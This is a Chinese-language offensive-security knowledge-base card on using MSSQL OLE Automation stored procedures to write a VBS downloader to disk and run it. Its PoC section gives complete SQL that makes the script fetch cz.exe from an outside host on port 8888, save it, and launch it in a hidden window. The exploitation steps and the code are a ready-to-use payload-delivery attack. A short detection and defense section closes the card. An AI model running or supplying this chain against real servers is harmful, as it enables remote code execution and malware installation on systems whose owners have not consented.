---
id: web-generic-sqli-mssql-ole-fso-vbs-downloader-wscript-shell-run
title: MSSQL OLE 自动化多 COM 对象写 VBS 下载器：Scripting.FileSystemObject 逐行写 c:\401.vbs（Msxml2.XMLHTTP + ADODB.Stream 下载 exe，wscript.sleep 后 ws.Run 隐藏启动），WScript.Shell Run 执行
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-ole-fso-write-vbs-downloader-wscript-run
tags:
- mssql
- sql-server
- ole-automation
- sp-oacreate
- filesystemobject
- wscript-shell
- vbs
- xmlhttp
- adodb-stream
- payload-delivery
- windows
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1472
  verified_at: '2026-12-21T13:50:14+08:00'
  notes: 已对照原文与全部11图核对：scripting.filesystemobject createtextfile c:\401.vbs + 逐行 writeline VBS（Msxml2.XMLHTTP GET、ADODB.Stream Mode=3 Type=1 Write responseBody SaveToFile c:\cz.exe,2、wscript.sleep 8000、ws.Run c:\cz.exe,0）+ wscript.shell run c:\401.vbs 与原文图5 SQL 逐句一致；dedup=new（related 4/new 16，与 XMLHTTP 直下、FSO 写 webshell、xp_cmdshell 写 VBS 三个既有卡差异成立），dedup_review 成立；卡内无译者/厂商/研究项目名；未实机复现。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-ole-fso-vbs-downloader-wscript-shell-run/
draft: false
kb_aliases:
- MSSQL OLE 写 VBS 下载器
- sp_oacreate scripting.filesystemobject 401.vbs
- sp_oacreate wscript.shell run vbs
- MS SQL COM 对象 XMLHTTP ADODB.Stream 下载
- sp_oamethod writeline vbs
---

## 一句话结论

MSSQL sysadmin 且可开 OLE 自动化时，可用 `sp_OACreate 'scripting.filesystemobject'` + `sp_OAMethod 'createtextfile', @f out, 'c:\401.vbs', 1` + 逐行 `writeline` 写出一个 VBS 下载器（Msxml2.XMLHTTP GET → ADODB.Stream 二进制保存 c:\cz.exe → `wscript.sleep 8000` → `ws.Run "c:\cz.exe",0`），再用 `sp_OACreate 'wscript.shell'` + `sp_OAMethod @s,'run',NULL,'c:\401.vbs'` 启动，由 wscript 完成下载与隐藏执行。

## 原理

- **OLE 自动化 = SQL Server 进程内的 COM 调用**：`sp_OACreate`、`sp_OAMethod`、`sp_OASetProperty` 可直接实例化并驱动 Windows 上的 COM 对象；前提是 `Ole Automation Procedures` 已开启。
- **多 COM 对象协作（原文图 3）**：
  1. `Scripting.FileSystemObject`：`createtextfile` 建 VBS 脚本文件（第 5 参数 1 = 覆盖），`writeline` 逐行写入 VBS 语句；
  2. `WScript.Shell`：`run` 执行该 VBS；
  3. VBS 内 `CreateObject("Msxml2.XMLHTTP")` 发 GET 下载 exe，`CreateObject("ADODB.Stream")` 以 `Mode=3`、`Type=1`、`Open`、`Write(psp.responseBody)`、`SaveToFile "c:\cz.exe",2` 落盘，`wscript.sleep 8000` 等待，`ws.Run "c:\cz.exe",0` 隐藏启动。
- **为什么绕道写 VBS**：SQL 里直接用 OLE 的 XMLHTTP+ADODB.Stream 需一次性取回 `responseBody` 到 SQL 变量（受 varbinary 长度等限制）；写成 VBS 后下载、落盘、启动都在 wscript 进程内完成，不依赖 xp_cmdshell、不占 SQL 变量，且 `wscript.sleep` + `Run ...,0` 可延时隐藏执行。
- **执行主体**：SQL Server 服务账户（写 VBS 与创建 wscript 进程时继承其令牌与权限）。
- **约束**：`Ole Automation Procedures` 需开启；SQL 服务账户可写目标目录（原文写 `c:\401.vbs`、`c:\cz.exe`）；目标能出网访问 HTTP 载荷；wscript/WSH 未被禁用。

## 触发条件

- 当前会话为 MSSQL sysadmin（或可执行 `sp_OACreate` / `sp_configure` 的等价权限）。
- 目标为 Windows，存在 Scripting.FileSystemObject、WScript.Shell、Msxml2.XMLHTTP、ADODB.Stream 等 COM 组件与 wscript.exe。
- SQL Server 服务账户对目标目录可写、目标可出网下载载荷。

## 利用步骤

1. 开启 OLE 自动化（`sp_configure 'show advanced options',1; RECONFIGURE; sp_configure 'Ole Automation Procedures',1; RECONFIGURE;`）。
2. `sp_oacreate 'scripting.filesystemobject'` 创建 FSO；`sp_oamethod @o,'createtextfile',@f out,'c:\401.vbs',1` 建脚本文件。
3. 逐行 `sp_oamethod @f,'writeline',NULL,'<VBS 语句>'` 写入下载器（XMLHTTP、ADODB.Stream、sleep、Run 各行）。
4. `sp_oacreate [wscript.shell],@s out` 后 `sp_oamethod @s,[run],NULL,[c:\401.vbs]` 执行 VBS。
5. VBS 下载 `http://<host>:8888/cz.exe` 到 `c:\cz.exe`，sleep 8 秒后以隐藏窗口启动。

## PoC

```sql
/* Creation of VB downloader script */
declare @o int, @f int, @t int, @ret int ,@a int
exec sp_oacreate 'scripting.filesystemobject', @o out
exec sp_oamethod @o, 'createtextfile', @f out, 'c:\401.vbs', 1
exec @ret = sp_oamethod @f, 'writeline', NULL, 'Set psp = CreateObject("Msxml2.XMLHTTP")'
exec @ret = sp_oamethod @f, 'writeline', NULL, 'Set ws=WScript.CreateObject("WScript.Shell")'
exec @ret = sp_oamethod @f, 'writeline', NULL, 'psp.Open "GET","http://221.x.x.x:8888/cz.exe",0'
exec @ret = sp_oamethod @f, 'writeline', NULL, 'psp.Send()'
exec @ret = sp_oamethod @f, 'writeline', NULL, 'Set aGet = CreateObject("ADODB.Stream")'
exec @ret = sp_oamethod @f, 'writeline', NULL, 'aGet.Mode = 3'
exec @ret = sp_oamethod @f, 'writeline', NULL, 'aGet.Type = 1'
exec @ret = sp_oamethod @f, 'writeline', NULL, 'aGet.Open()'
exec @ret = sp_oamethod @f, 'writeline', NULL, 'aGet.Write(psp.responseBody)'
exec @ret = sp_oamethod @f, 'writeline', NULL, 'aGet.SaveToFile "c:\cz.exe",2'
exec @ret = sp_oamethod @f, 'writeline', NULL, 'wscript.sleep 8000'
exec @ret = sp_oamethod @f, 'writeline', NULL, 'ws.Run "c:\cz.exe",0'

/* Execution of VB downloader script */
DECLARE @s int EXEC sp_oacreate [wscript.shell], @s out
EXEC sp_oamethod @s,[run],NULL, [c:\401.vbs]
```

## 变体与关联

- 对比 [[web-generic-sqli-mssql-ole-xmlhttp-adodb-stream-webshell-download]]：该卡在 SQL 内直接 `sp_OACreate Microsoft.XMLHTTP` + `ADODB.Stream` 下载写盘（一次性 responseBody）；本卡改为 FSO 落 VBS 下载器再由 wscript 执行下载与启动。
- 对比 [[web-generic-sqli-mssql-ole-fso-write-webshell-av-survive]]：同样 FSO `createtextfile` + `writeline`，但该卡写 ASP 木马文本、走 Web 控制；本卡写 VBS 下载器并执行。
- 对比 [[pentest-c2-xpcmdshell-echo-write-vbs-downloader-32bit-payload]]：同为 VBS 下载器（XMLHTTP+ADODB.Stream），但该卡用 xp_cmdshell 逐行 echo 落盘；本卡走 OLE FSO，不经 cmd。
- 同篇关联：[[web-generic-sqli-mssql-ole-adodb-stream-hex-direct-file-write]]（ADODB.Stream 直写 HEX，无下载）、[[web-generic-sqli-mssql-agent-job-cmdexec-ftp-download]]（SQL Agent 作业 CMDEXEC）。

## 检测与防御

- **检测**：SQL 侧 `sp_oacreate` 参数连续出现 `scripting.filesystemobject`、`wscript.shell`，`writeline` 内容含 `Msxml2.XMLHTTP`、`ADODB.Stream`；SQL Server 服务账户写出 `.vbs`；wscript.exe 由 sqlservr.exe 派生并在 8 秒左右启动 `c:\*.exe`；`Ole Automation Procedures` 被开启。
- **防御**：保持 Ole Automation Procedures 关闭；SQL Server 服务账户最小权限、禁止写根目录与可执行目录；软件限制策略禁用 wscript/cscript；出站白名单；监控 sqlservr.exe 派生进程与文件写入；开启 SQL Server Audit。
